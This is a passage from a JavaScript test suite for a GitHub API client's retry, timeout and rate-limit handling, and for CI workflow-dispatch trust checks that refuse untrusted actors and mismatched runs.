  assert.deepEqual(await github("GET", PULLS_PATH), []);
  assert.equal(gh.sent.length, 2);
});

test("createGitHub sends a GET whose fetch threw again", async () => {
  const gh = flaky([new TypeError("fetch failed"), { status: 200, body: "[]" }]);
  const github = createGitHub({ ...gh.options, random: () => 1 });
  assert.deepEqual(await github("GET", PULLS_PATH), []);
  assert.deepEqual(gh.slept, [2000]);
});

test("createGitHub gives up on a GET after three 5xx answers and raises the last status", async () => {
  const gh = flaky([{ status: 500 }, { status: 502 }, { status: 503 }, { status: 200 }]);
  const github = createGitHub({ ...gh.options, random: () => 0.5 });
  await assert.rejects(github("GET", PULLS_PATH), (error) => error instanceof GitHubError && error.status === 503);
  assert.equal(gh.sent.length, 3);
  assert.deepEqual(gh.slept, [1000, 2000]);
});

test("createGitHub sends a 404, a 403 and a POST answered 500 once", async () => {
  const gh = flaky([{ status: 404 }, { status: 403 }, { status: 500 }]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  await assert.rejects(github("GET", "/missing"), (error) => error.status === 404);
  await assert.rejects(github("GET", "/refused"), (error) => error.status === 403);
  await assert.rejects(github("POST", "/repos/o/r/dispatches", {}), (error) => error.status === 500);
  assert.equal(gh.sent.length, 3);
  assert.deepEqual(gh.slept, []);
});

const FIELDS_PATH = "/repos/o/r/issues/7/issue-field-values";
test("createGitHub sends a resendOnce write answered 500 again once and returns the next answer", async () => {
  const gh = flaky([{ status: 500 }, { status: 200, body: '[{"issue_field_id":1}]' }]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  assert.deepEqual(await github("POST", FIELDS_PATH, {}, {}, { resendOnce: true }), [{ issue_field_id: 1 }]);
  assert.deepEqual(gh.sent, [`POST ${FIELDS_PATH}`, `POST ${FIELDS_PATH}`]);
  assert.deepEqual(gh.slept, [3000]);
});

test("createGitHub sends a resendOnce write that lost its socket again once", async () => {
  const reset = Object.assign(new TypeError("fetch failed"), { cause: { code: "ECONNRESET" } });
  const gh = flaky([reset, { status: 200, body: "[]" }]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  assert.deepEqual(await github("POST", FIELDS_PATH, {}, {}, { resendOnce: true }), []);
  assert.equal(gh.sent.length, 2);
});

test("createGitHub raises a resendOnce write's second 5xx and sends no third", async () => {
  const gh = flaky([{ status: 500 }, { status: 502 }, { status: 200, body: "[]" }]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  await assert.rejects(github("POST", FIELDS_PATH, {}, {}, { resendOnce: true }), (error) => error instanceof GitHubError && error.status === 502);
  assert.equal(gh.sent.length, 2);
  assert.deepEqual(gh.slept, [3000]);
});

test("createGitHub never resends a resendOnce write answered 429 or 403", async () => {
  const limited = { "x-ratelimit-remaining": "0", "x-ratelimit-reset": "9999999999", "retry-after": "60" };
  for (const answer of [{ status: 429, headers: limited }, { status: 403, body: '{"message":"secondary rate limit"}' }]) {
    const gh = flaky([answer, { status: 200, body: "[]" }]);
    const github = createGitHub({ ...gh.options, random: () => 0, latch: { guard: (f) => f, waitOut: async () => {}, waits: () => false } });
    await assert.rejects(github("POST", FIELDS_PATH, {}, {}, { resendOnce: true }), (error) => error.status === answer.status);
    assert.equal(gh.sent.length, 1, String(answer.status));
  }
});

test("createGitHub sends a write not marked resendOnce once on a 500", async () => {
  const gh = flaky([{ status: 500 }, { status: 200, body: "[]" }]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  await assert.rejects(github("POST", FIELDS_PATH, {}), (error) => error.status === 500);
  assert.equal(gh.sent.length, 1);
  assert.deepEqual(gh.slept, []);
});

const ISSUE_QUERY = 'query($n: Int!) { repository(owner: "o", name: "r") { issue(number: $n) { title } } }';
const dropped = () => Object.assign(new TypeError("fetch failed"), { cause: { code: "ECONNRESET" } });

test("createGitHub sends a GraphQL query that answered 502 or lost its socket again", async () => {
  const gh = flaky([{ status: 502 }, dropped(), { status: 200, body: '{"data":{"ok":true}}' }]);
  const github = createGitHub({ ...gh.options, random: () => 0.5 });
  assert.deepEqual(await github("POST", "/graphql", { query: ISSUE_QUERY, variables: { n: 1 } }), { data: { ok: true } });
  assert.deepEqual(gh.sent, ["POST /graphql", "POST /graphql", "POST /graphql"]);
  assert.deepEqual(gh.slept, [1000, 2000]);
});

test("createGitHub sends a GraphQL query again when a comment or the shorthand starts it", async () => {
  const gh = flaky([dropped(), { status: 200, body: '{"data":{}}' }, dropped(), { status: 200, body: '{"data":{}}' }]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  await github("POST", "/graphql", { query: `# the closer\n${ISSUE_QUERY}` });
  await github("POST", "/graphql", { query: "{ viewer { login } }" });
  assert.equal(gh.sent.length, 4);
});

test("createGitHub sends a GraphQL mutation once, on a 500 and on a dropped socket", async () => {
  const mutation = "mutation($id: ID!) { resolveReviewThread(input: {threadId: $id}) { thread { id } } }";
  const mixed = `${ISSUE_QUERY}\nmutation M { addStar(input: {}) { clientMutationId } }`;
  const hashed = 'query Q { search(query: "#1", type: ISSUE, first: 1) { issueCount } } mutation M { addStar(input: {}) { clientMutationId } }';
  const gh = flaky([{ status: 500 }, dropped(), dropped(), dropped()]);
  const github = createGitHub({ ...gh.options, random: () => 0 });
  await assert.rejects(github("POST", "/graphql", { query: mutation, variables: { id: "t" } }), (error) => error.status === 500);
  await assert.rejects(github("POST", "/graphql", { query: mutation, variables: { id: "t" } }), TypeError);
  await assert.rejects(github("POST", "/graphql", { query: mixed, operationName: "M" }), TypeError);
  await assert.rejects(github("POST", "/graphql", { query: hashed, operationName: "M" }), TypeError);
  assert.equal(gh.sent.length, 4);
  assert.deepEqual(gh.slept, []);
});

test("createGitHub waits at most 60 s on 5xx answers across all its calls", async () => {
  const gh = flaky(Array.from({ length: 40 }, () => ({ status: 500 })));
  const github = createGitHub({ ...gh.options, random: () => 1, now: () => 0 });
  for (let call = 0; call < 11; call += 1) {
    await assert.rejects(github("GET", PULLS_PATH), (error) => error.status === 500);
  }
  assert.deepEqual(gh.slept.slice(-2), [2000, 4000]);
  assert.equal(gh.slept.reduce((sum, ms) => sum + ms, 0), 60000);
  assert.equal(gh.sent.length, 10 * 3 + 1);
});

const hung = (sent) => async (url, init) => {
  sent.push(url);
  return new Promise((_, reject) => init.signal.addEventListener("abort", () => reject(init.signal.reason)));
};

test("createGitHub aborts a GET that never answers and sends it again", async () => {
  const sent = [];
  const slept = [];
  const github = createGitHub({
    token: "t",
    apiUrl: "https://api.example",
    fetchImpl: hung(sent),
    attemptTimeoutMs: 5,
    sleep: async (ms) => slept.push(ms),
    random: () => 0.5,
    log: () => {},
  });
  await assert.rejects(github("GET", PULLS_PATH), (error) => error.name === "TimeoutError");
  assert.equal(sent.length, 3);
  assert.deepEqual(slept, [1000, 2000]);
});

test("createGitHub never aborts a slow POST and sends it once", async () => {
  const sent = [];
  const github = createGitHub({
    token: "t",
    apiUrl: "https://api.example",
    fetchImpl: async (url, init) => {
      sent.push(init.method);
      await new Promise((resolve) => setTimeout(resolve, 30));
      if (init.signal?.aborted) {
        throw init.signal.reason;
      }
      return new Response(null, { status: 204 });
    },
    attemptTimeoutMs: 5,
    sleep: async () => {},
    log: () => {},
  });
  assert.equal(await github("POST", "/repos/o/r/actions/workflows/pr-unblock-fix-ci.yml/dispatches", {}), null);
  assert.deepEqual(sent, ["POST"]);
});

test("createGitHub aborts a GraphQL query that never answers and sends it again", { timeout: 5000 }, async () => {
  const sent = [];
  const slept = [];
  const github = createGitHub({
    token: "t",
    apiUrl: "https://api.example",
    fetchImpl: hung(sent),
    attemptTimeoutMs: 5,
    sleep: async (ms) => slept.push(ms),
    random: () => 0.5,
    log: () => {},
  });
  await assert.rejects(github("POST", "/graphql", { query: "query { viewer { login } }" }), (error) => error.name === "TimeoutError");
  assert.equal(sent.length, 3);
  assert.deepEqual(slept, [1000, 2000]);
});

test("createGitHub never aborts a slow GraphQL mutation and sends it once", async () => {
  const sent = [];
  const github = createGitHub({
    token: "t",
    apiUrl: "https://api.example",
    fetchImpl: async (url, init) => {
      sent.push(init.method);
      await new Promise((resolve) => setTimeout(resolve, 30));
      if (init.signal?.aborted) {
        throw init.signal.reason;
      }
      return new Response('{"data":{}}', { status: 200 });
    },
    attemptTimeoutMs: 5,
    sleep: async () => {},
    log: () => {},
  });
  assert.deepEqual(await github("POST", "/graphql", { query: "mutation { a }" }), { data: {} });
  assert.deepEqual(sent, ["POST"]);
});

test("createGitHub sends a GraphQL query answered 502 again and a GraphQL mutation answered 502 once", async () => {
  const gh = flaky([{ status: 502 }, { status: 200, body: '{"data":{"n":1}}' }, { status: 502 }, { status: 200 }]);
  const github = createGitHub({ ...gh.options, random: () => 0.5 });
  assert.deepEqual(await github("POST", "/graphql", { query: "query { n }" }), { data: { n: 1 } });
  await assert.rejects(github("POST", "/graphql", { query: "mutation { a }" }), (error) => error instanceof GitHubError && error.status === 502);
  assert.deepEqual(gh.sent, ["POST /graphql", "POST /graphql", "POST /graphql"]);
  assert.deepEqual(gh.slept, [1000]);
});

test("withRetry over createGitHub sends a query or a mutation that keeps failing on the network 3 times", async () => {
  for (const [query, sends, attempts] of [["query { n }", 3, 1], ["mutation { a }", 3, 3]]) {
    const gh = flaky(Array.from({ length: 20 }, () => new TypeError("fetch failed")));
    const github = withRetry(createGitHub({ ...gh.options, random: () => 0 }), { sleep: async () => {}, random: () => 0 });
    await assert.rejects(github("POST", "/graphql", { query }), (error) => error.message === "fetch failed" && error.attempts === attempts);
    assert.equal(gh.sent.length, sends, query);
  }
});

test("a GraphQL query answered 502 with retry-after is not sent again, and the next call sends nothing", async () => {
  const gh = flaky([{ status: 502, headers: { "retry-after": "60" } }, { status: 200 }, { status: 200 }]);
  const latch = createRateLimitLatch({ now: () => 0, log: () => {}, fail: () => {}, limits: () => ({}), stopFile: null });
  const github = createGitHub({ ...gh.options, random: () => 0, latch });
  await assert.rejects(github("POST", "/graphql", { query: "query { n }" }), RateLimitStop);
  assert.equal(gh.sent.length, 1);
  await assert.rejects(github("GET", PULLS_PATH), RateLimitStop);
  assert.equal(gh.sent.length, 1);
});

function latchClock({ hold = false, start = 0, tick = 0 } = {}) {
  const clock = { now: start };
  const slept = [];
  let failed = 0;
  const latch = createRateLimitLatch({
    now: () => (clock.now += tick),
    log: () => {},
    fail: () => {
      failed += 1;
    },
    limits: () => ({}),
    stopFile: null,
    hold,
  });
  const sleep = async (ms) => {
    slept.push(ms);
    clock.now += ms;
  };
  return { slept, latch, failed: () => failed, options: { latch, sleep, now: () => clock.now } };
}
const secondaryLimit = (seconds) => ({ status: 403, headers: { "retry-after": String(seconds) }, body: '{"message":"You have exceeded a secondary rate limit."}' });

test("createGitHub waits on the rate latch for a reset within the budget, and refuses one past it", async () => {
  const gh = flaky([secondaryLimit(30), { status: 200, body: '[{"number":7}]' }, secondaryLimit(20), { status: 200, body: "[]" }, secondaryLimit(120)]);
  const { slept, failed, options } = latchClock();
  const github = createGitHub({ ...gh.options, ...options, random: () => 0 });
  assert.deepEqual(await github("GET", PULLS_PATH), [{ number: 7 }]);
  assert.deepEqual(slept, [31_000]);
  assert.equal(failed(), 0, "a read that rode the limit out fails nothing");
  await assert.rejects(github("POST", "/graphql", { query: "mutation { a }" }), (error) => error instanceof GitHubError && error.status === 403);
  assert.equal(failed(), 1, "a refused mutation, never resent, fails the step");
  assert.deepEqual(await github("GET", PULLS_PATH), []);
  assert.deepEqual(slept, [31_000, 21_000]);
  assert.deepEqual(gh.sent, [`GET ${PULLS_PATH}`, `GET ${PULLS_PATH}`, "POST /graphql", `GET ${PULLS_PATH}`]);
  await assert.rejects(github("GET", PULLS_PATH), (error) => error instanceof GitHubError && error.status === 403);
  await assert.rejects(github("GET", PULLS_PATH), RateLimitStop);
  assert.equal(gh.sent.length, 5);
  assert.equal(failed(), 3);
});

test("a read answered retry-after 1 at the end of a second waits it out, not refused by the clock moving on", async () => {
  const gh = flaky([secondaryLimit(1), { status: 200, body: '[{"number":7}]' }]);
  const { failed, options } = latchClock({ start: 970, tick: 5 });
  const github = createGitHub({ ...gh.options, ...options, random: () => 0 });
  assert.deepEqual(await github("GET", PULLS_PATH), [{ number: 7 }]);
  assert.equal(failed(), 0);
  assert.equal(gh.sent.length, 2);
});

test("a read answered retry-after 60 mid-second still fits the 60 s budget and is resent", async () => {
  const gh = flaky([secondaryLimit(60), { status: 200, body: '[{"number":7}]' }]);
  const { failed, slept, options } = latchClock({ start: 500 });
  const github = createGitHub({ ...gh.options, ...options, random: () => 0 });
  assert.deepEqual(await github("GET", PULLS_PATH), [{ number: 7 }]);
  assert.equal(failed(), 0);
  assert.deepEqual(slept, [61_500]);
});

test("a read answered retry-after 0 mid-second waits out the 60 s fallback, as on a whole second", async () => {
  const gh = flaky([secondaryLimit(0), { status: 200, body: '[{"number":7}]' }]);
  const { failed, slept, options } = latchClock({ start: 500 });
  const github = createGitHub({ ...gh.options, ...options, random: () => 0 });
  assert.deepEqual(await github("GET", PULLS_PATH), [{ number: 7 }]);
  assert.equal(failed(), 0);
  assert.deepEqual(slept, [60_500]);
});

test("a read that rides out a short rate limit leaves the process green", () => {
  const script = `
    import { createGitHub } from "./.github/scripts/lib/github-client.mjs";
    const answers = [
      new Response('{"message":"You have exceeded a secondary rate limit."}', { status: 403, headers: { "retry-after": "1" } }),
      new Response('[{"number":7}]', { status: 200 }),
    ];
    const github = createGitHub({ token: "t", fetchImpl: async () => answers.shift() });
    console.log("read=" + JSON.stringify(await github("GET", "/repos/o/r/pulls")));
    process.exitCode = 0;
  `;
  const root = path.join(HERE, "../../..");
  const run = spawnSync(process.execPath, ["--input-type=module", "-e", script], { cwd: root, encoding: "utf8", env: { ...process.env, RESOLVED_CONFIG: "", RUNNER_TEMP: "", API_BUDGET_HOLD: "" } });
  assert.match(run.stdout, /read=\[\{"number":7\}\]/);
  assert.doesNotMatch(run.stdout, /::error::/);
  assert.equal(run.status, 0);
});

test("a trust check whose read a holding rate latch refuses stops the lane, never proceeds", async () => {
  const pull = readFileSync(path.join(FIXTURES, "api-pull-42.json"), "utf8");
  const limited = () => new Response('{"message":"API rate limit exceeded for installation ID 1."}', { status: 403, headers: { "x-ratelimit-limit": "5000", "x-ratelimit-remaining": "0", "x-ratelimit-reset": "3600", "x-ratelimit-resource": "core" } });
  const run = (answerPull) => {
    const { options } = latchClock({ hold: true });
    const fetchImpl = async (url) => (url.endsWith("/pulls/42") ? answerPull() : new Response(JSON.stringify(HEAD_REF_AT), { status: 200 }));
    const github = createGitHub({ token: "t", apiUrl: "https://api.example", fetchImpl, log: () => {}, ...options });
    return gate({ eventName: "workflow_dispatch", event: fixture("event-workflow-dispatch.json"), github, prNumber: "42" });
  };
  assert.deepEqual(await run(() => new Response(pull, { status: 200 })), PROCEED);
  const held = await run(limited);
  assert.equal(held.proceed, "false");
  assert.equal(held["head-sha"], "");
});

test("createGitHub counts the time a failed attempt took against the 60 s budget", async () => {
  let clock = 0;
  const sent = [];
  const slept = [];
  const github = createGitHub({
    token: "t",
    apiUrl: "https://api.example",
    fetchImpl: async (url) => {
      sent.push(url);
      clock += 28_000;
      throw new DOMException("The operation was aborted due to timeout", "TimeoutError");
    },
    now: () => clock,
    sleep: async (ms) => {
      slept.push(ms);
      clock += ms;
    },
    random: () => 1,
    log: () => {},
  });
  await assert.rejects(github("GET", PULLS_PATH), (error) => error.name === "TimeoutError");
  assert.equal(sent.length, 2);
  assert.deepEqual(slept, [2000]);
});

const limitedResponse = (seconds) => {
  const { status, headers, body } = secondaryLimit(seconds);
  return new Response(body, { status, headers });
};

test("createGitHub waits out the rate latch before an attempt's timeout starts, so the resent read goes out live", async () => {
  const clock = { now: 0 };
  const latch = createRateLimitLatch({ now: () => clock.now, log: () => {}, fail: () => {}, limits: () => ({}), stopFile: null });
  const sleep = async (ms) => {
    clock.now += ms;
    await new Promise((resolve) => setTimeout(resolve, 80));
  };
  const answers = [limitedResponse(1), new Response('[{"number":7}]', { status: 200 })];
  const aborted = [];
  const fetchImpl = async (_url, init) => {
    aborted.push(init.signal.aborted);
    init.signal.throwIfAborted();
    return answers.shift();
  };
  const github = createGitHub({ token: "t", apiUrl: "https://api.example", fetchImpl, latch, sleep, now: () => clock.now, attemptTimeoutMs: 30, random: () => 0, log: () => {} });
  assert.deepEqual(await github("GET", PULLS_PATH), [{ number: 7 }]);
  assert.deepEqual(aborted, [false, false], "the resent read goes out once, on a live signal");
});

test("createGitHub keeps the rate latch's wait out of the 60 s server-retry budget", async () => {
  const clock = { now: 0 };
  const latch = createRateLimitLatch({ now: () => clock.now, log: () => {}, fail: () => {}, limits: () => ({}), stopFile: null });
  const slept = [];
  const sleep = async (ms) => {
    slept.push(ms);
    clock.now += ms;
  };
  const answers = [() => limitedResponse(55), () => ((clock.now += 5000), new Response("{}", { status: 500 })), () => new Response('[{"number":7}]', { status: 200 })];
  let sent = 0;
  const fetchImpl = async () => answers[sent++]();
  const github = createGitHub({ token: "t", apiUrl: "https://api.example", fetchImpl, latch, sleep, now: () => clock.now, random: () => 0, log: () => {} });
  assert.deepEqual(await github("GET", PULLS_PATH), [{ number: 7 }]);
  assert.equal(sent, 3);
  assert.deepEqual(slept, [56_000, 0]);
});

const FAKE_TOKEN = "fake-secret-marker-9c41";

test("createGitHub raises a non-network fetch error at once and never logs its message", async () => {
  const lines = [];
  let sent = 0;
  const github = createGitHub({
    token: FAKE_TOKEN,
    apiUrl: "https://api.example",
    fetchImpl: async () => {
      sent += 1;
      throw new TypeError(`Headers.append: "Bearer ${FAKE_TOKEN}\n" is an invalid header value.`);
    },
    sleep: async () => {},
    log: (line) => lines.push(line),
  });
  await assert.rejects(github("GET", PULLS_PATH), TypeError);
  assert.equal(sent, 1);
  assert.ok(!lines.join("\n").includes(FAKE_TOKEN));
});

test("a network failure's retry line names the error and its code, not its message", async () => {
  const lines = [];
  const answers = [Object.assign(new TypeError("fetch failed"), { cause: Object.assign(new Error(`connect to ${FAKE_TOKEN}`), { code: "ECONNRESET" }) })];
  const github = createGitHub({
    token: "t",
    apiUrl: "https://api.example",
    fetchImpl: async () => {
      if (answers.length > 0) throw answers.shift();
      return new Response("[]", { status: 200 });
    },
    sleep: async () => {},
    random: () => 0,
    log: (line) => lines.push(line),
  });
  assert.deepEqual(await github("GET", PULLS_PATH), []);
  assert.equal(lines.length, 1);
  assert.match(lines[0], /failed \(TypeError ECONNRESET\)/);
  assert.ok(!lines[0].includes(FAKE_TOKEN));
});

test("commitPulls never logs the REST error's message when it falls back to GraphQL", async () => {
  const lines = [];
  const pulls = await readCommitPulls({
    repository: REPOSITORY,
    sha: HEAD_SHA,
    readRest: async () => {
      throw new TypeError(`Headers.append: "Bearer ${FAKE_TOKEN}\n" is an invalid header value.`);
    },
    readGraphQL: async () => associated(GRAPHQL_PULL_42).data,
    log: (line) => lines.push(line),
  });
  assert.equal(pulls[0].number, 42);
  assert.equal(lines.length, 1);
  assert.ok(!lines[0].includes(FAKE_TOKEN));
});

const RUN_DISPATCHER_WORKFLOW = ".github/workflows/pr-dispatch-feedback.yml";
const REVIEW_WORKFLOW = ".github/workflows/pr-review-hosted.yml";
const SECURITY_WORKFLOW = ".github/workflows/pr-review-security-hosted.yml";
const UPSTREAMS = `${REVIEW_WORKFLOW} ${SECURITY_WORKFLOW}`;
const UPSTREAM_RUN_ID = "38779135732";
const upstreamRoute = `GET /repos/${REPOSITORY}/actions/runs/${UPSTREAM_RUN_ID}`;
const UPSTREAM = {
  id: Number(UPSTREAM_RUN_ID),
  name: "pr-review-hosted",
  path: REVIEW_WORKFLOW,
  event: "pull_request",
  status: "completed",
  head_branch: "feat/lane-probe",
  head_sha: HEAD_SHA,
  actor: LANES_BOT,
  triggering_actor: LANES_BOT,
  repository: { id: 1, full_name: REPOSITORY },
  head_repository: { id: 1, full_name: REPOSITORY },
};
const RUN_DISPATCHER = {
  path: RUN_DISPATCHER_WORKFLOW,
  name: "pr-dispatch-feedback",
  event: "workflow_run",
  actor: LANES_BOT,
  triggering_actor: LANES_BOT,
};
const runRecord = (name = `pr-feedback-dispatched-${UPSTREAM_RUN_ID}-${SELF_RUN_ID}`) =>
  listing(record({ name }));

const dispatcherJobsRoute = `${dispatcherRoute}/jobs?per_page=100`;
const CAPTURED_JOBS = fixture("api-run-dispatcher-jobs.json");
const capturedJob = (name) => CAPTURED_JOBS.jobs.find((job) => job.name === name);
const dispatchJob = (overrides = {}) => ({
  ...capturedJob("Dispatch"),
  run_id: Number(DISPATCHER_RUN_ID),
  started_at: "2026-10-11T12:00:10Z",
  ...overrides,
});
const otherJob = (overrides = {}) => ({ ...capturedJob("Post Verify Notes"), run_id: Number(DISPATCHER_RUN_ID), ...overrides });
const jobsListing = (...jobs) => ({ total_count: jobs.length, jobs });

function runDispatcherRoutes({ dispatcher = {}, upstream = {}, artifacts = runRecord(), jobs = jobsListing(dispatchJob()), ...rest } = {}) {
  return {
    ...dispatcherRoutes({ dispatcher: { ...RUN_DISPATCHER, ...dispatcher }, artifacts, ...rest }),
    [upstreamRoute]: upstream instanceof GitHubError ? upstream : { ...UPSTREAM, ...upstream },
    [dispatcherJobsRoute]: jobs,
  };
}

const runDispatched = (options) =>
  dispatched({
    runDispatcherWorkflow: RUN_DISPATCHER_WORKFLOW,
    runDispatcherUpstreams: UPSTREAMS,
    lanesAppId: String(LANES_BOT.id),
    ...options,
  });

test("workflow_run dispatcher: a review run at the PR head proceeds and reads the upstream run", async () => {
  const github = fakeGitHub(runDispatcherRoutes());
  assert.deepEqual(await runDispatched({ github }), PROCEED);
  assert.ok(github.calls.includes(upstreamRoute));
  assert.ok(github.calls.includes(compareRoute));
});

const QUEUED_JOB = jobsListing(
  otherJob({ started_at: "2026-10-11T12:00:06Z" }),
  dispatchJob({ started_at: "2026-10-11T12:10:26Z" }),
);
const queuedRoutes = ({ created, updated = "2026-10-11T12:30:00Z", jobs = QUEUED_JOB }) =>
  runDispatcherRoutes({ dispatcher: { status: "completed", updated_at: updated }, self: { created_at: created }, jobs });

test("workflow_run dispatcher: the window runs from the Dispatch job's start, so a runner wait does not count", async () => {
  const github = fakeGitHub(queuedRoutes({ created: "2026-10-11T12:11:08Z" }));
  assert.deepEqual(await runDispatched({ github }), PROCEED);
  assert.ok(github.calls.includes(dispatcherJobsRoute));
});

test("workflow_run dispatcher: the captured jobs listing of a run whose Dispatch job queued 10m22s proceeds", async () => {
  const jobs = jobsListing(...CAPTURED_JOBS.jobs.map((job) => ({ ...job, run_id: Number(DISPATCHER_RUN_ID) })));
  const github = fakeGitHub(
    runDispatcherRoutes({
      dispatcher: { status: "completed", created_at: "2026-11-24T00:32:20Z", run_started_at: "2026-11-24T00:32:20Z", updated_at: "2026-11-24T00:43:29Z" },
      self: { created_at: "2026-11-24T00:43:24Z" },
      jobs,
    }),
  );
  assert.deepEqual(await runDispatched({ github }), PROCEED);
});

for (const [label, routes] of [
  ["the dispatch came 10m01s after the Dispatch job started", { created: "2026-10-11T12:20:27Z" }],
  ["the jobs read fails", { created: "2026-10-11T12:11:08Z", jobs: new GitHubError(500, "jobs") }],
  ["the dispatcher run lists no Dispatch job", {
    created: "2026-10-11T12:11:08Z",
    jobs: jobsListing(otherJob({ started_at: "2026-10-11T12:00:06Z" })),
  }],
  ["the Dispatch job is still queued", {
    created: "2026-10-11T12:11:08Z",
    jobs: jobsListing(dispatchJob({ status: "queued", started_at: "2026-10-11T12:10:26Z" })),
  }],
  ["the Dispatch job listed is of another attempt", {
    created: "2026-10-11T12:11:08Z",
    jobs: jobsListing(dispatchJob({ run_attempt: 2, started_at: "2026-10-11T12:10:26Z" })),
  }],
  ["the dispatcher run lists two started Dispatch jobs at its attempt", {
    created: "2026-10-11T12:11:08Z",
    jobs: jobsListing(dispatchJob({ started_at: "2026-10-11T12:10:26Z" }), dispatchJob({ id: 2, started_at: "2026-10-11T12:10:26Z" })),
  }],
  ["the Dispatch job listed is of another run", {
    created: "2026-10-11T12:11:08Z",
    jobs: jobsListing(dispatchJob({ run_id: 1, started_at: "2026-10-11T12:10:26Z" })),
  }],
  ["the Dispatch job has no start time", {
    created: "2026-10-11T12:11:08Z",
    jobs: jobsListing(dispatchJob({ started_at: null })),
  }],
  ["the dispatch came after the dispatcher run's last update", { created: "2026-10-11T12:11:08Z", updated: "2026-10-11T12:11:07Z" }],
]) {
  test(`workflow_run dispatcher: refused with untrusted-actor when ${label}`, async () => {
    const github = fakeGitHub(queuedRoutes(routes));
    assert.deepEqual(await runDispatched({ github }), STOPPED("untrusted-actor"));
  });
}

test("dispatcher: a push dispatcher's window still runs from its run's start and reads no jobs", async () => {
  const github = fakeGitHub({
    ...dispatcherRoutes({ dispatcher: { updated_at: "2026-10-11T12:30:00Z" }, self: { created_at: "2026-10-11T12:10:06Z" } }),
    [dispatcherJobsRoute]: jobsListing(dispatchJob({ started_at: "2026-10-11T12:09:00Z" })),
  });
  assert.deepEqual(await dispatched({ github }), STOPPED("untrusted-actor"));
  assert.ok(!github.calls.includes(dispatcherJobsRoute));
});

test("workflow_run dispatcher: a security review run at the PR head proceeds", async () => {
  const github = fakeGitHub(
    runDispatcherRoutes({ upstream: { path: SECURITY_WORKFLOW, name: "pr-review-security-hosted" } }),
  );
  assert.deepEqual(await runDispatched({ github }), PROCEED);
});

for (const [label, overrides] of [
  ["the upstream is another workflow", { upstream: { path: ".github/workflows/ci.yml" } }],
  ["the upstream only shares the review workflow's name", {
    upstream: { path: ".github/workflows/copy.yml", name: "pr-review-hosted" },
  }],
  ["the upstream path names the review workflow at another ref", {
    upstream: { path: `${REVIEW_WORKFLOW}@refs/heads/feat/x` },
  }],
  ["the upstream ran on push", { upstream: { event: "push" } }],
  ["the upstream ran on pull_request_target", { upstream: { event: "pull_request_target" } }],
  ["the upstream ran on a fork's head", {
    upstream: { head_repository: { id: 2, full_name: "stranger/claude-code-plugins" } },
  }],
  ["the upstream belongs to another repository", {
    upstream: { repository: { id: 2, full_name: "stranger/claude-code-plugins" } },
  }],
  ["the upstream reviewed an older head", { upstream: { head_sha: BASE_SHA } }],
  ["the upstream read is another run", { upstream: { id: 38779135733 } }],
  ["the upstream read fails", { upstream: new GitHubError(404, "run") }],
  ["the dispatcher is the push dispatcher's workflow", { dispatcher: { path: DISPATCHER_WORKFLOW } }],
  ["the dispatcher ran on another branch", { dispatcher: { head_branch: "feat/forged" } }],
  ["the dispatcher's head is not on the default branch", { compare: { status: "diverged" } }],
  ["the dispatcher re-run was triggered by the lanes App", {
    dispatcher: { run_attempt: 2, triggering_actor: LANES_BOT },
  }],
  ["the record names this run under the push dispatcher's prefix", {
    artifacts: runRecord(`pr-unblock-dispatched-${UPSTREAM_RUN_ID}-${SELF_RUN_ID}`),
  }],
  ["the record names another dispatched run", {
    artifacts: runRecord(`pr-feedback-dispatched-${UPSTREAM_RUN_ID}-38155580530`),
  }],
  ["the record names this run but no upstream", {
    artifacts: runRecord(`pr-feedback-dispatched-${SELF_RUN_ID}`),
  }],
  ["the record names two dispatched runs", {
    artifacts: runRecord(`pr-feedback-dispatched-${UPSTREAM_RUN_ID}-${SELF_RUN_ID}-38155580530`),
  }],
  ["the upstream was started by an unlisted account", {
    upstream: { actor: { login: "stranger", id: 999, type: "User" }, triggering_actor: { login: "stranger", id: 999, type: "User" } },
  }],
  ["the upstream was re-run by an unlisted account", {
    upstream: { triggering_actor: { login: "stranger", id: 999, type: "User" } },
  }],
  ["the upstream names no actor", { upstream: { actor: undefined } }],
]) {
  test(`workflow_run dispatcher: refused with untrusted-actor when ${label}`, async () => {
    const github = fakeGitHub(
      runDispatcherRoutes({ dispatcher: { status: "completed" }, ...overrides }),
    );
    assert.deepEqual(await runDispatched({ github }), STOPPED("untrusted-actor"));
  });
}

test("workflow_run dispatcher: refused when the lanes App id is not passed, since its review then vouches for nothing", async () => {
  const github = fakeGitHub(runDispatcherRoutes());
  assert.deepEqual(await runDispatched({ github, lanesAppId: "" }), STOPPED("untrusted-actor"));
});

test("workflow_run dispatcher: a review a listed human started proceeds", async () => {
  const github = fakeGitHub(runDispatcherRoutes({ upstream: { actor: KYLE, triggering_actor: KYLE } }));
  assert.deepEqual(await runDispatched({ github }), PROCEED);
});

const RELAY_WORKFLOW = ".github/workflows/pr-review-comment-relay.yml";
const RELAY = {
  path: RELAY_WORKFLOW,
  name: "pr-review-comment-relay",
  event: "pull_request_review_comment",
  actor: KYLE,
  triggering_actor: KYLE,
  pull_requests: [{ number: 42 }],
};
const STRANGER_USER = { login: "stranger", id: 999, type: "User" };
const relayDispatched = (options) => runDispatched({ runDispatcherRelay: RELAY_WORKFLOW, ...options });

test("workflow_run dispatcher: a listed human's relayed review comment at the PR head proceeds", async () => {
  const github = fakeGitHub(runDispatcherRoutes({ upstream: RELAY }));
  assert.deepEqual(await relayDispatched({ github }), PROCEED);
  assert.ok(github.calls.includes(upstreamRoute));
});

for (const [label, upstream, options = {}] of [
  ["the gate names no relay", RELAY, { runDispatcherRelay: "" }],
  ["the gate passes no relay input", RELAY, { runDispatcherRelay: undefined }],
  ["the relay ran on pull_request", { ...RELAY, event: "pull_request" }],
  ["the relay ran on pull_request_review", { ...RELAY, event: "pull_request_review" }],
  ["the relay was started by the lanes App", { ...RELAY, actor: LANES_BOT, triggering_actor: LANES_BOT }],
  ["the relay was started by an unlisted account", { ...RELAY, actor: STRANGER_USER, triggering_actor: STRANGER_USER }],
  ["the relay was re-run by an unlisted account", { ...RELAY, triggering_actor: STRANGER_USER }],
  ["the relay was re-run by the lanes App", { ...RELAY, triggering_actor: LANES_BOT }],
  ["the relay names no actor", { ...RELAY, actor: undefined }],
  ["the relay's listed actor is denied", RELAY, { deniedActorIds: String(KYLE.id) }],
  ["the relay names another PR", { ...RELAY, pull_requests: [{ number: 43 }] }],
  ["the relay names no PR", { ...RELAY, pull_requests: [] }],
